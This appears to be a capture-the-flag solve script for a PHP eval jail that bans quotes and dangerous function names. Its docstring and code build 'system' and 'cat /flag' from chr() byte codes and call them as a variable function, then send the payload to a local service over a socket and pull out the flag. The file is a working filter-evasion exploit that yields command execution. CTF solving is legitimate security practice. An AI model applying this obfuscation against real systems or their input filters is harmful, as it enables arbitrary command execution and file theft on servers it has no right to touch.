#!/usr/bin/env python3
"""Solution for misc-phpjail-noquotes ("paperdesk scratchpad").

The jail eval()s one statement after banning both quote characters, the
backtick, and the obvious dangerous names (`system`, `exec`, `include`, `flag`,
`cat`, ...). Banning quotes looks like it removes every string literal, and
with them every function name and path.

PHP does not need quotes to make a string: chr() turns an integer into a byte
and '.' concatenates. So the whole exploit is built from byte values:

    $f = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109);   // "system"
    $p = chr(99).chr(97).chr(116).chr(32).chr(47).chr(102)...;    // "cat /flag"
    $f($p);                                                       // variable function

A variable function call is just a string in a variable, which is why the
filter's name ban does not matter either.

Usage:  python3 solution/solve.py [--host 127.0.0.1] [--port 8093]
"""
import argparse
import re
import socket
import sys

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def chrs(text: str) -> str:
    return ".".join(f"chr({ord(c)})" for c in text)


def payload() -> str:
    return f"$f={chrs('system')};$p={chrs('cat /flag')};$f($p);"


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8093)
    args = ap.parse_args()

    src = payload()
    print(f"[*] payload is {len(src)} chars, built entirely from chr() codes")
    with socket.create_connection((args.host, args.port), timeout=10) as s:
        s.sendall(src.encode() + b"\n")
        s.settimeout(8)
        out = b""
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk

    text = out.decode("utf-8", "replace")
    print(text.strip())
    m = FLAG_RE.search(text)
    if not m:
        print("[-] no flag in the response")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
